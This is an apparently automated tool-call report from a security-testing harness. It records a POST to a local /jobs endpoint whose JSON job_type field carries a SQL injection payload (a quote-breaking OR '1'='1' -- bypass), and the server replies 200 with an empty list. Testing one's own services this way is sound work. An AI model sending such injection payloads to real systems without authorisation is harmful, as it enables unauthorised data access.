# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: double_quote_or_true_bypass
- **Call ID**: 3EQcXEpo8qoKsnEn0k8Pq3J5uIs

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "\" OR \"1\"=\"1\" -- "}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (263 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 37

{"job_type": "\" OR \"1\"=\"1\" -- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 164ns, connect: 366.159µs, server: 1.304492ms, total: 1.899066ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:263] saved to /home/djx/yakit-projects/temp/http-request-934926342.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-2431491527.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:11:11 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
